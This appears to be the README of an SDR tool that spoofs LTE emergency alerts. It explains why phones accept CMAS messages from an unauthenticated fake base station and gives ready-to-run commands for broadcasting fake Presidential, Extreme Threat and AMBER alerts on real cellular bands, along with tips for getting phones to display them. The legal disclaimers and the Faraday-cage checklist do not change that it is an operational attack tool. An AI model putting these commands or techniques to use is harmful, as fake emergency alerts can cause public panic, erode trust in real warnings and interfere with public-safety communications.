# CMAS-HackRF: Emergency Alert Broadcast Tool

**Status: READY FOR TESTING**

A standalone tool for transmitting CMAS/PWS emergency alerts using HackRF One SDR (half-duplex TX-only).

---

## ⚠️ CRITICAL WARNING

**FOR AUTHORIZED SECURITY RESEARCH ONLY**

- **Only operate in a properly shielded Faraday cage**
- Unauthorized cellular transmission is **ILLEGAL** - federal crime
- You are solely responsible for legal compliance

---

## What This Tool Does

Generates valid LTE downlink broadcast signals containing SIB12 (System Information Block 12) with CMAS emergency alerts and transmits them via HackRF.

### Why Half-Duplex Works

Phones receive and display CMAS alerts **without completing authentication**. The tool only needs to broadcast:
1. **PSS/SSS** - Synchronization signals
2. **PBCH** - Master Information Block (MIB)  
3. **CRS** - Cell Reference Signals
4. **PDSCH** - SIB1, SIB2, and SIB12 with CMAS message

Phones will display the network name and receive the alert even though they can't complete attach!

---

## Quick Start

### 1. Installation

```bash
cd cmas-hackrf
chmod +x install.sh
./install.sh
```

### 2. Run Verification

```bash
python3 verify_signal.py
```

Expected output:
- SIB12 Encoding: ✓ PASS
- LTE Waveform: ✓ PASS
- Alert Types: ✓ PASS

### 3. Transmit Alert

```bash
# Interactive mode
sudo python3 cmas_hackrf_tx.py -i

# Quick presidential alert
sudo python3 cmas_hackrf_tx.py -t presidential -m "PRESIDENTIAL ALERT: Test."

# AMBER alert on Band 4
sudo python3 cmas_hackrf_tx.py -t amber -b 4 -m "AMBER ALERT: Missing child."
```

---

## Files

| File | Purpose |
|------|---------|
| `cmas_hackrf_tx.py` | **Main transmitter tool** |
| `sib12_encoder.py` | CMAS message encoding (3GPP TS 23.038/36.331) |
| `lte_phy.py` | LTE physical layer generator (3GPP TS 36.211) |
| `verify_signal.py` | Signal verification and testing |
| `install.sh` | Installation script |
| `requirements.txt` | Python dependencies |

---

## Technical Implementation

### SIB12 Encoding (3GPP TS 36.331)

```
SystemInformationBlockType12:
  - messageIdentifier-r9: 2 bytes (e.g., 0x1112 for Presidential)
  - serialNumber-r9: 2 bytes
  - warningMessageSegmentType-r9: 1 bit (last/not last)
  - warningMessageSegmentNumber-r9: 6 bits
  - warningMessageSegment-r9: GSM 7-bit packed message
  - dataCodingScheme-r9: 1 byte (0x01 = GSM 7-bit)
```

### CMAS Alert Types

| Hex | Type | Disable? |
|-----|------|----------|
| 0x1112 | Presidential | ❌ NO |
| 0x1113 | Extreme Threat | ✅ Yes |
| 0x1114 | Severe Threat | ✅ Yes |
| 0x1115 | AMBER Alert | ✅ Yes |
| 0x1116 | RMT Test | ✅ Yes |
| 0x1117 | Exercise | ✅ Yes |

### LTE Signal Structure

Each 10ms radio frame contains:
- **Subframe 0**: PSS, SSS, PBCH (MIB), SIB1
- **Subframe 5**: PSS, SSS, SIB2
- **Subframe 6**: SIB12 (CMAS message) on PDSCH

---

## Verification Results

```
✓ SIB12 Encoding - PER format correctly encoded/decoded
✓ LTE Waveform - Valid OFDM signal generated
✓ Alert Types - All 6 CMAS types supported
✓ Signal Files - Can save to .iq for analysis
```

---

## Usage Examples

### Interactive Mode
```bash
sudo python3 cmas_hackrf_tx.py -i
```

### Command Line
```bash
# Presidential alert, Band 12 (700 MHz), 60 seconds
sudo python3 cmas_hackrf_tx.py \
    -t presidential \
    -m "PRESIDENTIAL ALERT: This is a test." \
    -b 12 \
    --pci 1 \
    -g 47 \
    -d 60

# Extreme threat, Band 2 (1900 MHz), max power
sudo python3 cmas_hackrf_tx.py \
    -t extreme \
    -m "EXTREME ALERT: Severe weather." \
    -b 2 \
    -e 600 \
    --pci 42 \
    -g 47
```

### Generate Without Transmitting
```bash
# Create signal file
python3 cmas_hackrf_tx.py --dry-run -o alert.iq -d 10

# Transmit with hackrf_transfer
hackrf_transfer -t alert.iq -f 729000000 -s 7680000 -a 1 -x 47
```

---

## Signal Characteristics

- **Sample Rate**: 7.68 MHz (for 5 MHz bandwidth)
- **Bandwidth**: 5 MHz (25 RBs)
- **Subcarrier Spacing**: 15 kHz
- **FFT Size**: 512
- **CP**: Normal cyclic prefix
- **Duplex**: FDD (downlink only)

---

## Troubleshooting

### "Could not open HackRF"
```bash
# Check device
hackrf_info

# Fix permissions
sudo usermod -aG plugdev $USER
# Log out and back in
```

### Phone doesn't see network
- Ensure phone supports the LTE band you're using
- Try maximum TX gain (-g 47)
- Check antenna connection
- Verify frequency with SDR if possible

### Phone sees network but no alert
- Toggle airplane mode on phone
- Restart phone (clears SIB cache)
- Check message length (max 93 chars for single segment)
- Verify phone has emergency alerts enabled

---

## Safety Checklist

Before transmitting:
- [ ] Operating in Faraday cage / shielded room
- [ ] Authorized for research/testing
- [ ] No public safety impact
- [ ] Test PLMN (not real carrier)
- [ ] Minimal transmit duration
- [ ] Monitor for interference

---

## Legal

This tool implements publicly documented 3GPP standards for research purposes. Users are responsible for complying with:

- FCC Part 15/90 regulations (USA)
- ITU-R recommendations (international)
- Local telecommunications laws

Unauthorized broadcasting on cellular frequencies is illegal.

---

## Technical References

- 3GPP TS 36.211: Physical channels and modulation
- 3GPP TS 36.331: Radio Resource Control (RRC)
- 3GPP TS 23.041: Technical realization of CBS
- 3GPP TS 23.038: SMS Data Coding Scheme
- "This is Your President Speaking" (MobiSys 2019)

---

**Tool Status**: Ready for testing in controlled environment
**Version**: 1.0.0
**Last Updated**: 2026-03-18
